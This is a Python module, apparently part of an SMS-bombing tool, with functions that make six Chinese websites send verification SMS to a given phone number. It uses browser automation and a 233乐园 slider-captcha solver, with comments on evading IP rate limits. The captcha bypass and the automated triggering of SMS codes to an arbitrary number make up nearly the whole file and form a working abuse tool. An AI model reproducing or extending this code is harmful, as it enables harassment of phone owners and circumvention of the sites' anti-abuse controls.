import time
import re
from common import logger, capture, mask_phone

# lmt/znz 同站点：缓存最近一次成功结果，供紧随其后的 znz 复用（避免 IP 频控）
_LMT_LAST_RESULT = None

def leyuan233(tab, browser, phone, dry_run=True):
    """107 233乐园开发者中心（2026-12-22 重写为纯 HTTP）：https://dev.233leyuan.com/#/login?type=code

    链路：
      1) POST /apiserv/developer/cp/login/getVerifyCode {type:4,i18n:false,phone}
         - code=200            -> 已发码（干净 IP 常见）
         - code=151000         -> "触发图形验证码"，要走拼图
      2) GET  /apiserv/developer/cp/login/create/captcha
         -> {image: 背景图(base64), param.blockImage: 拼图块整列(带 alpha), token, type:"blockPuzzle"}
      3) 拼图定位：缺口处是拼图块的**压暗副本**，所以把两张图都转成「色度」(r/(r+g+b))
         再做掩码模板匹配，对整体明暗免疫；RGB 三个通道 + 灰度 CCOEFF 四票取共识。
         实测四票完全一致，相关系数 0.95+。
      4) POST /apiserv/developer/cp/login/verify/captcha {token, pointJson:"{x,y}"}
         注意 x 必须是 **图片坐标系(0~310)**，y 固定 5（前端源码：
         `pointJson: JSON.stringify({x:(拖动距离/340*310).toFixed(0), y:5})`）。
      5) 拿到 verificationToken 后重发 getVerifyCode，body 里带 verificationToken。

    坑：verify 失败几次会被 IP 限流（16202 验证失败数过多），所以宁可跳过没把握的图，
    也不要连发。
    """
    import json as _json
    import requests

    HOST = 'https://developer-apk-api.mgsapi.online/apiserv/developer/cp/login'
    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')

    s = requests.Session()
    s.trust_env = False
    s.headers.update({'user-agent': UA, 'accept': 'application/json, text/plain, */*',
                      'content-type': 'application/json',
                      'origin': 'https://dev.233leyuan.com',
                      'referer': 'https://dev.233leyuan.com/'})

    def send(vtoken=None):
        d = {'type': 4, 'i18n': False, 'phone': int(phone)}
        if vtoken:
            d['verificationToken'] = vtoken
        r = s.post(HOST + '/getVerifyCode', data=_json.dumps(d), timeout=25)
        try:
            return r.json()
        except Exception:
            return {'raw': r.text[:200]}

    def create():
        j = s.get(HOST + '/create/captcha', timeout=25).json()
        if not j.get('data'):
            return None
        d = j['data']
        prm = d.get('param') or {}
        if isinstance(prm, str):
            prm = _json.loads(prm)
        return {'token': d.get('token'), 'image': d.get('image'),
                'block': prm.get('blockImage')}

    def solve(cap):
        """色度掩码匹配四票共识，返回 (x, 置信度, 各票 x)。"""
        import base64
        import io

        import cv2
        import numpy as np
        from PIL import Image

        bg = np.array(Image.open(io.BytesIO(base64.b64decode(cap['image']))).convert('RGB'))
        strip = np.array(Image.open(io.BytesIO(base64.b64decode(cap['block']))).convert('RGBA'))
        a = strip[:, :, 3]
        ys, xs = np.where(a > 30)
        if not len(ys):
            return None, 0.0, []
        y0, y1 = int(ys.min()), int(ys.max()) + 1
        x1 = int(xs.max()) + 1
        mask = (a[y0:y1, :x1] > 30).astype(np.uint8) * 255
        piece = strip[y0:y1, :x1, :3]
        if piece.shape[0] > bg.shape[0] or piece.shape[1] > bg.shape[1]:
            return None, 0.0, []

        def chroma(img, ch):
            tot = img.astype(np.float32).sum(axis=2, keepdims=True) + 1e-6
            return (img.astype(np.float32) / tot)[:, :, ch]

        votes, confs = [], []
        try:
            for ch in (0, 1, 2):
                m = cv2.matchTemplate(chroma(bg, ch), chroma(piece, ch),
                                      cv2.TM_CCORR_NORMED, mask=mask)
                _, mx, _, loc = cv2.minMaxLoc(m)
                votes.append(int(loc[0]))
                confs.append(float(mx))
            m2 = cv2.matchTemplate(cv2.cvtColor(bg, cv2.COLOR_RGB2GRAY),
                                   cv2.cvtColor(piece, cv2.COLOR_RGB2GRAY),
                                   cv2.TM_CCOEFF_NORMED, mask=mask)
            _, mx2, _, loc2 = cv2.minMaxLoc(m2)
            votes.append(int(loc2[0]))
            confs.append(float(mx2))
        except Exception as ex:
            logger.info(f'233乐园失败：拼图匹配异常 {type(ex).__name__}: {ex}')
            return None, 0.0, []
        x = max(set(votes), key=votes.count)
        return x, sum(confs) / len(confs), votes

    def verify(token, x):
        payload = {'token': token, 'pointJson': _json.dumps({'x': str(x), 'y': 5})}
        r = s.post(HOST + '/verify/captcha', data=_json.dumps(payload), timeout=25)
        try:
            return r.json()
        except Exception:
            return {'raw': r.text[:200]}

    body = send()
    logger.info(f'----233乐园{mask_phone(phone)}----：{body}')
    if isinstance(body, dict) and body.get('code') == 200:
        return body
    if not isinstance(body, dict) or body.get('code') != 151000:
        logger.info('233乐园失败：首发生码返回异常')
        return None

    for attempt in range(1, 5):
        cap = create()
        if not cap:
            logger.info(f'233乐园第{attempt}次：create/captcha 无数据')
            time.sleep(2)
            continue
        x, conf, votes = solve(cap)
        if x is None:
            continue
        logger.info(f'233乐园第{attempt}次：拼图 x={x} conf={conf:.3f} votes={votes}')
        if dry_run:
            logger.info('233乐园 dry-run 通过（已算出拼图缺口）')
            return None
        if len(set(votes)) > 1 and (max(set(votes), key=votes.count) - min(votes)) > 6:
            logger.info('233乐园：四票分歧过大，换一张')
            continue
        v = verify(cap['token'], x)
        logger.info(f'233乐园第{attempt}次 verify：{str(v)[:160]}')
        if isinstance(v, dict) and v.get('code') == 200:
            body2 = send(v.get('data'))
            logger.info(f'----233乐园{mask_phone(phone)}----：{body2}')
            if isinstance(body2, dict) and body2.get('code') == 200:
                return body2
            return None
        if '失败数过多' in str(v.get('message')):
            logger.info('233乐园失败：校验失败次数过多，IP 被临时限制')
            return None
        time.sleep(1)
    logger.info('233乐园失败：多次换图仍未通过拼图')
    return None

def qyiliao(tab, browser, phone, dry_run=True):
    """q医疗：短信登录页填手机号 -> /sendMobile"""
    tab.get('https://ucenter.cn-healthcare.com/rlogin/tologin?redirectUrl=https://www.cn-healthcare.com/articlewm/20221130/content-1475807.html')
    time.sleep(2)
    tel = tab.ele('css=#memUserIdSms', timeout=8)
    if not tel:
        logger.info('q医疗失败：未找到手机号输入框'); return None
    tel.input(phone)
    if dry_run:
        logger.info('q医疗 dry-run 通过'); return None
    agree = tab.ele('css=#mvalCode', timeout=3)
    if agree:
        agree.click()
    btn = tab.ele('css=#getvcode', timeout=5)
    if not btn:
        logger.info('q医疗失败：未找到验证码按钮'); return None
    tab.listen.start(targets='/sendMobile')
    try:
        btn.click()
        time.sleep(1)
        pkt = tab.listen.wait(timeout=10)
    except Exception as e:
        logger.info(f'q医疗失败：{type(e).__name__}: {e}')
        tab.listen.stop()
        return None
    tab.listen.stop()
    if not pkt:
        logger.info('q医疗失败：未拿到响应'); return None
    try:
        res = pkt.response.body
    except Exception as e:
        logger.info(f'q医疗失败：响应体读取失败 {e}'); return None
    logger.info(f'----q医疗{mask_phone(phone)}----：{res}')
    return res




def sd(tab, browser, phone, dry_run=True):
    """闪德(0101ssd)：注册页填手机号 -> /user/sendmsg"""
    tab.get('https://www.0101ssd.com/')
    time.sleep(2)
    e = tab.ele('css=body > div.headNewH > div.headNewTop > div > div > div.statusStyle > a', timeout=8)
    if not e:
        logger.info('闪德失败：未找到登录入口'); return None
    e.click()
    time.sleep(0.8)
    e = tab.ele('css=body > div.headNewH > div.headNewTop > div > div > div.statusStyle > div > a:nth-child(2)', timeout=5)
    if e:
        e.click()
        time.sleep(0.8)
    tel = tab.ele('css=#mobileRiste', timeout=8)
    if not tel:
        logger.info('闪德失败：未找到手机号输入框'); return None
    tel.input(phone)
    if dry_run:
        logger.info('闪德 dry-run 通过'); return None
    btn = tab.ele('css=#risteSend', timeout=5)
    if not btn:
        logger.info('闪德失败：未找到验证码按钮'); return None
    tab.listen.start(targets='https://www.0101ssd.com/user/sendmsg')
    try:
        btn.click()
        pkt = tab.listen.wait(timeout=10)
    except Exception as ex:
        logger.info(f'闪德失败：{type(ex).__name__}: {ex}')
        tab.listen.stop()
        return None
    tab.listen.stop()
    if not pkt:
        logger.info('闪德失败：未拿到响应'); return None
    try:
        res = pkt.response.body
    except Exception as ex:
        logger.info(f'闪德失败：响应体读取失败 {ex}'); return None
    logger.info(f'----闪德{mask_phone(phone)}----：{res}')
    return res


def sftc(tab, browser, phone, dry_run=True):
    """顺丰同城：登录页切短信登录 -> /api/websms"""
    tab.get('https://passtc.sf-express.com/ucenter/userlogin?platform=crm&redirect_url=https%3A%2F%2Fshopic.sf-express.com%2Fcrm%2Fcommon%2Frender%2Fproduct%2Fcrm%2Fpage%2Findex%3Fplatform%3D3000818&return_url=https%3A%2F%2Fshopic.sf-express.com%2Fcrm%2Fcommon%2Fsetstoken')
    time.sleep(3)
    sw = tab.ele('css=#main > div.login-box > div > div.crm-login-option > div > span', timeout=8)
    if sw:
        sw.click()
        time.sleep(0.8)
    tel = tab.ele('css=#main > div.login-box > div > form > div.login-userphone > div.input-item > input', timeout=8)
    if not tel:
        logger.info('顺丰同城失败：未找到手机号输入框'); return None
    tel.input(phone)
    if dry_run:
        logger.info('顺丰同城 dry-run 通过'); return None
    btn = tab.ele('css=#main > div.login-box > div > form > div.login-num-vcode > div.num-vcode-switch > span', timeout=5)
    if not btn:
        logger.info('顺丰同城失败：未找到验证码按钮'); return None
    tab.listen.start(targets='https://passtc.sf-express.com/api/websms')
    try:
        btn.click()
        pkt = tab.listen.wait(timeout=10)
    except Exception as e:
        logger.info(f'顺丰同城失败：{type(e).__name__}: {e}')
        tab.listen.stop()
        return None
    tab.listen.stop()
    if not pkt:
        logger.info('顺丰同城失败：未拿到响应'); return None
    try:
        res = pkt.response.body
    except Exception as e:
        logger.info(f'顺丰同城失败：响应体读取失败 {e}'); return None
    logger.info(f'----顺丰同城{mask_phone(phone)}----：{res}')
    return res


def wyyyx(tab, browser, phone, dry_run=True):
    """网易云游戏：登录弹窗填手机号 -> 同意协议 -> /phone-captchas"""
    tab.get('https://cg.163.com/#/mobile')
    time.sleep(4)
    # 关闭引导/横屏遮罩
    for sel in ('css=#app > div.slide.confirm-shade.popup.landscape > div > button',
                'css=.confirm-shade button'):
        e = tab.ele(sel, timeout=3)
        if e:
            try:
                e.click()
            except Exception:
                e.click(by_js=True)
            time.sleep(1)
            break
    # 打开登录弹窗
    entry = tab.ele('css=#app > header > div > div > div.nav-con > div.nav-userinfo > div.login-btn > div', timeout=8)
    if not entry:
        logger.info('网易云游戏失败：未找到登录入口'); return None
    try:
        entry.click()
    except Exception:
        entry.click(by_js=True)
    time.sleep(2)
    # 填手机号
    tel = tab.ele('css=#app input[type=tel]', timeout=8)
    if not tel:
        logger.info('网易云游戏失败：未找到手机号输入框'); return None
    tel.input(phone)
    if dry_run:
        logger.info('网易云游戏 dry-run 通过'); return None
    # 发送按钮
    btn = None
    for b in tab.eles('css=#app .g-Btn-green2'):
        if '验证码' in (b.text or '') or '获取' in (b.text or ''):
            btn = b
            break
    if not btn:
        btn = tab.ele('css=#app > div.login-confirm.confirm-shade.fadein > div > div.cofirm-cont > div > div > div.login-box.login-phone > div.g-Btn.g-Btn-green2', timeout=4)
    if not btn:
        logger.info('网易云游戏失败：未找到验证码按钮'); return None

    tab.listen.start(targets='/phone-captchas')
    try:
        try:
            btn.click()
        except Exception:
            btn.click(by_js=True)
        time.sleep(1.5)
        # 关键：协议确认弹窗，必须点“同意”才会真正发起短信请求
        confirm = tab.ele('css=body > div.confirm-shade.fadein > div > div > div.cofirm-btns.double > a.g-Btn.g-Btn-green2', timeout=4)
        if not confirm:
            confirm = tab.ele('text=同意', timeout=2)
        if confirm:
            try:
                confirm.click()
            except Exception:
                confirm.click(by_js=True)
        pkt = tab.listen.wait(timeout=12)
    except Exception as e:
        logger.info(f'网易云游戏失败：{type(e).__name__}: {e}')
        tab.listen.stop()
        return None
    tab.listen.stop()
    if not pkt:
        logger.info('网易云游戏失败：未拿到响应'); return None
    try:
        res = pkt.response.body
    except Exception as e:
        logger.info(f'网易云游戏失败：响应体读取失败 {e}'); return None
    status = getattr(pkt.response, 'status', None)
    logger.info(f'----网易云游戏{mask_phone(phone)}----：HTTP {status} {res}')
    if status and status >= 400:
        return None
    return res if res else {'success': True, 'http': status}




def ycy(tab, browser, phone, dry_run=True):
    """异次元(网易)：登录页填手机号 -> sms 接口"""
    tab.get('https://wap.avg.163.com/login')
    time.sleep(2)
    tel = tab.ele('css=#avgMobileLoginForm > div.mobile-input.form-input > input', timeout=8)
    if not tel:
        logger.info('异次元失败：未找到手机号输入框'); return None
    tel.input(phone)
    if dry_run:
        logger.info('异次元 dry-run 通过'); return None
    btn = tab.ele('css=#avgMobileLoginForm > div.code-input-line.form-input > button > span', timeout=5)
    if not btn:
        logger.info('异次元失败：未找到验证码按钮'); return None
    tab.listen.start(targets='sms')
    try:
        btn.click()
        pkt = tab.listen.wait(timeout=10)
    except Exception as e:
        logger.info(f'异次元失败：{type(e).__name__}: {e}')
        tab.listen.stop()
        return None
    tab.listen.stop()
    if not pkt:
        logger.info('异次元失败：未拿到响应'); return None
    try:
        res = pkt.response.body
    except Exception as e:
        logger.info(f'异次元失败：响应体读取失败 {e}'); return None
    logger.info(f'----异次元{mask_phone(phone)}----：{res}')
    return res

# 本文件站点清单：新增站点函数后把名字加进这里，main.py 自动汇总
FUNCTIONS = [leyuan233, qyiliao, sd, sftc, wyyyx, ycy]
